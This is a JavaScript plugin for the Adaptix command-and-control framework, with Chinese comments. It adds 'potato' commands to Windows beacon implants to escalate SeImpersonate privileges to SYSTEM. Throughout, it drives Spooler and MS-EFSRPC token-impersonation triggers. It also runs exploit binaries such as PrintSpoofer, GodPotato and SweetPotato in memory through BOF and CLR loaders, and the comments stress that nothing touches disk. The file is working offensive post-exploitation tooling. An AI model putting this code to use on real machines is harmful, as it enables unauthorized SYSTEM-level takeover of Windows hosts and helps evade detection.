// ============================================================================
// potato-kit —— Adaptix 插件入口（axs）
// 放置：与 bin/ 同级（ax.script_dir() 指向本文件所在目录）
// 载入：客户端 → 主菜单 AxScript → Script manager → Load new → 选本文件
//
// 本 fork 的客户端 API 约定（已按 AdaptixClient/Headers/Client/AxScript 核对）：
//   ax.create_command(name, description, example, message)  -> 命令对象
//   ax.create_commands_group(name, [commands...])           -> 命令组对象
//   ax.register_commands_group(group, agents, os, listeners)
//   command.setPreHook(function (agentId, cmdline, parsed_json, ...args) {})
//   ax.execute_alias(agentId, cmdline, "execute bof ...", "Task: ...", hook?)
// ============================================================================

var metadata = {
    name: "potato-kit",
    description: "SeImpersonate 土豆家族（Win7+），BOF 内存执行"
};

// ---------- 公共：定位 bin/ 目录（script_dir() 一般已带结尾 /，这里再兜一层）----------
var kitDir = function () {
    var d = ax.script_dir();
    if (d.length && d[d.length - 1] !== "/" && d[d.length - 1] !== "\\")
        d = d + "/";
    return d;
};

// ---------- 公共：跑 potato_tail.<arch>.o ----------
// mode 与 bof/potato_tail.c 对应：0 自检 / 1 Spooler / 2 变体触发 / 3 等外部触发
var runTail = function (id, cmdline, mode, cmd, taskName, hook) {
    var bof = kitDir() + "bin/potato_tail." + ax.arch(id) + ".o";
    var p   = ax.bof_pack("int,wstr", [mode, cmd]);
    var line = 'execute bof "' + bof + '" ' + p;
    if (hook)
        ax.execute_alias(id, cmdline, line, taskName, hook);
    else
        ax.execute_alias(id, cmdline, line, taskName);
};

// mode 0：尾段自检（同用户），确认 BOF 通道与本机管道/令牌路径可用
var _c_selftest = ax.create_command("selftest", "Verify the BOF tail (pipe + token) works",
                                    "potato selftest");
_c_selftest.setPreHook(function (id, cmdline, parsed_json) {
    runTail(id, cmdline, 0, "", "Task: potato selftest (BOF)");
});

// mode 1 且无 cmd：spooler 触发后把 SYSTEM 令牌塞进当前会话（不落地）
var _c_token = ax.create_command("token", "Impersonate SYSTEM via Spooler (no new process)",
                                 "potato token");
_c_token.setPreHook(function (id, cmdline, parsed_json) {
    var hook = function (task) {
        if (/BeaconUseToken -> SYSTEM/.test(task.text))
            ax.agent_set_impersonate(task.agent, "SYSTEM", true);
        return task;
    };
    runTail(id, cmdline, 1, "", "Task: potato token (BOF, spooler)", hook);
});

// mode 1 且带 cmd：spooler 触发后以 impersonate 后的身份起进程
var _c_run = ax.create_command("run", "Spawn a process via Spooler",
                               "potato run C:\\Windows\\System32\\cmd.exe /c whoami");
_c_run.addArgString("cmd", true);
_c_run.setPreHook(function (id, cmdline, parsed_json) {
    runTail(id, cmdline, 1, parsed_json["cmd"], "Task: potato spawn (BOF, spooler)");
});

// mode 2：EFS-RPC 触发（EfsPotato / SharpEfsPotato 路线，MS-EFSRPC EfsRpcOpenFileRaw）
// 不带 cmd → 触发后把 SYSTEM 令牌塞进当前会话；带 cmd → 以 SYSTEM 起进程
var _c_efs = ax.create_command("efs", "Impersonate SYSTEM via MS-EFSRPC (EfsPotato route)",
                               "potato efs");
_c_efs.addArgString("cmd", false);
_c_efs.setPreHook(function (id, cmdline, parsed_json) {
    var hook = function (task) {
        if (/BeaconUseToken -> SYSTEM/.test(task.text))
            ax.agent_set_impersonate(task.agent, "SYSTEM", true);
        return task;
    };
    runTail(id, cmdline, 2, parsed_json["cmd"] || "", "Task: potato efs (BOF, MS-EFSRPC)", hook);
});

// mode 4：DCOM / RpcSs / WinRM 变体触发（尚未移植，调用会返回明确错误）
var _c_dcom = ax.create_command("dcom", "DCOM/RpcSs variant trigger (not ported yet)",
                               "potato dcom");
_c_dcom.setPreHook(function (id, cmdline, parsed_json) {
    runTail(id, cmdline, 4, "", "Task: potato dcom (BOF)");
});

// ---------- 上游原生 EXE 内存执行（PrintSpoofer.exe / JuicyPotatoNG.exe / RoguePotato.exe）----------
// 目录约定：bin/upstream/<name>.<arch>.exe   （<arch> = x64 / x86，由 ax.arch(id) 选）
var _c_up = ax.create_command("up", "Run an upstream potato EXE in memory (native PE)", "potato up PrintSpoofer -i");
_c_up.addArgString("exe", true);
_c_up.addArgString("args", false);
_c_up.setPreHook(function (id, cmdline, parsed_json) {
    var name = parsed_json["exe"];
    var args = parsed_json["args"] || "";
    var path = kitDir() + "bin/upstream/" + name + "." + ax.arch(id) + ".exe";
    if (!ax.file_exists(path)) {
        ax.console_message(id, "missing upstream binary: " + path, "error");
        return;
    }
    var b64 = ax.encode_file("base64", path);
    // EXE 的 CRT 拿到的 argv[0] 必须是程序名 —— 否则 wmain 里的参数解析会错位
    var winCmd = name + "." + ax.arch(id) + ".exe";
    if (args && args.length) winCmd += " " + args;
    var p = ax.bof_pack("bytes,wstr", [b64, winCmd]);
    var bof = kitDir() + "bin/pe_run." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, 'execute bof "' + bof + '" ' + p, "Task: potato up " + name + " (in-memory)");
});

// ---------- .NET 程序集内存执行（SweetPotato / GodPotato，CLR 托管）----------
var _c_asm = ax.create_command("asm", "Run a .NET assembly in memory (CLR hosted)", "potato asm SweetPotato -c whoami");
_c_asm.addArgString("exe", true);
_c_asm.addArgString("args", false);
_c_asm.setPreHook(function (id, cmdline, parsed_json) {
    var name = parsed_json["exe"];
    var args = parsed_json["args"] || "";
    var path = kitDir() + "bin/upstream/" + name + "." + ax.arch(id) + ".exe";
    var runner = kitDir() + "bin/ClrRunner.dll";
    if (!ax.file_exists(path)) { ax.console_message(id, "missing assembly: " + path, "error"); return; }
    if (!ax.file_exists(runner)) { ax.console_message(id, "missing ClrRunner.dll: " + runner, "error"); return; }
    var p = ax.bof_pack("bytes,bytes,wstr", [ax.encode_file("base64", runner), ax.encode_file("base64", path), args]);
    var bof = kitDir() + "bin/clr_run." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, 'execute bof "' + bof + '" ' + p, "Task: potato asm " + name + " (CLR, in-memory)");
});

var cmd_potato = ax.create_command("potato", "SeImpersonate potato family (memory-only BOF)");
cmd_potato.addSubCommands([_c_selftest, _c_token, _c_run, _c_efs, _c_up, _c_asm, _c_dcom]);

var group_potato = ax.create_commands_group("potato-kit", [cmd_potato]);
ax.register_commands_group(group_potato, ["beacon"], ["windows"], []);
